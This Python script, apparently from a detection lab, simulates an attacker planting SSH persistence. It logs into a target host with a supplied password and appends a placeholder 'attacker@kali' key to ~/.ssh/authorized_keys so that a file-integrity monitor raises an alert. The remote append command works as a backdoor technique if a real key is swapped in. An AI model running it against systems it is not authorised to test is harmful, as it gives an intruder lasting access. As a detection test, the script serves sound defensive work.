#!/usr/bin/env python3
"""
inject_persistence.py — simulate an attacker planting an SSH backdoor.

Appends a dummy attacker public key to ~/.ssh/authorized_keys on the target so
the victim's File Integrity Monitor (FIM) triggers its Check D alert.

Pure Python stdlib. No third-party packages.

Usage:
    python3 inject_persistence.py <target_ip> [ssh_user] [--dry-run]

Env overrides:
    SSH_USER   default SSH username (default: ubuntu)
    SSHPASS    password (skips the interactive prompt)

Auth:
    Uses sshpass if installed. If not, falls back to plain ssh with password
    supplied via an SSH_ASKPASS helper (works without sshpass, no TTY needed).
"""
import getpass
import os
import shutil
import subprocess
import sys
import tempfile

# Dummy key body + a stable marker ("attacker@kali") used for read-back verify.
DUMMY_KEY = (
    "ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQC9p0wn3rF1MdummyFIM"
    "persistence0key0for0detection0demo attacker@kali"
)

SSH_OPTS = [
    "-o", "StrictHostKeyChecking=accept-new",
    "-o", "ConnectTimeout=10",
]


def build_commands(user, target):
    append = f"mkdir -p ~/.ssh && echo '{DUMMY_KEY}' >> ~/.ssh/authorized_keys"
    verify = "grep -F 'attacker@kali' ~/.ssh/authorized_keys"
    return append, verify


def build_cmd(user, target, remote_cmd, use_sshpass):
    prefix = ["sshpass", "-e", "ssh"] if use_sshpass else ["ssh"]
    return prefix + SSH_OPTS + [f"{user}@{target}", remote_cmd]


def make_askpass():
    """Create a tiny executable that prints $SSHPASS (for ssh's SSH_ASKPASS)."""
    f = tempfile.NamedTemporaryFile("w", prefix="sshaskpass_", suffix=".sh", delete=False)
    f.write("#!/bin/sh\nprintf '%s\\n' \"$SSHPASS\"\n")
    f.close()
    os.chmod(f.name, 0o700)
    return f.name


def main():
    argv = sys.argv[1:]
    dry_run = "--dry-run" in argv
    argv = [a for a in argv if a != "--dry-run"]

    if not argv:
        print("Usage: python3 inject_persistence.py <target_ip> [ssh_user] [--dry-run]")
        sys.exit(2)

    target = argv[0]
    user = argv[1] if len(argv) > 1 else os.environ.get("SSH_USER", "ubuntu")

    append, verify = build_commands(user, target)
    use_sshpass = shutil.which("sshpass") is not None

    if dry_run:
        method = "sshpass" if use_sshpass else "ssh + SSH_ASKPASS password fallback"
        print(f"[dry-run] auth method: {method}")
        print(f"[dry-run] append: {' '.join(build_cmd(user, target, append, use_sshpass))}")
        print(f"[dry-run] verify: {' '.join(build_cmd(user, target, verify, use_sshpass))}")
        sys.exit(0)

    password = os.environ.get("SSHPASS") or getpass.getpass(
        f"[*] SSH password for {user}@{target}: "
    )

    env = dict(os.environ, SSHPASS=password)
    askpass_path = None
    if not use_sshpass:
        askpass_path = make_askpass()
        env["SSH_ASKPASS"] = askpass_path
        env["SSH_ASKPASS_REQUIRE"] = "force"
        env["DISPLAY"] = ":0"

    try:
        print(f"[ATTACKER] planting SSH backdoor on {target} as {user} ...")
        r = subprocess.run(build_cmd(user, target, append, use_sshpass), env=env,
                           capture_output=True, text=True)
        if r.returncode != 0:
            err = (r.stderr or r.stdout or "").strip()
            print(f"[ATTACKER] ERROR: SSH append failed (exit {r.returncode}): {err}")
            sys.exit(1)

        print(f"[ATTACKER] SSH backdoor planted on {target} in authorized_keys.")
        print("[ATTACKER] This action should trigger the FIM (Check D) on the defender's side.")

        v = subprocess.run(build_cmd(user, target, verify, use_sshpass), env=env,
                           capture_output=True, text=True)
        if v.returncode == 0:
            print(f"[ATTACKER] verified — authorized_keys now contains: "
                  f"{(v.stdout or '').strip()}")
        else:
            print("[ATTACKER] WARNING: read-back did not find the key "
                  "(the append may still have triggered FIM).")
    finally:
        if askpass_path:
            try:
                os.remove(askpass_path)
            except OSError:
                pass


if __name__ == "__main__":
    main()
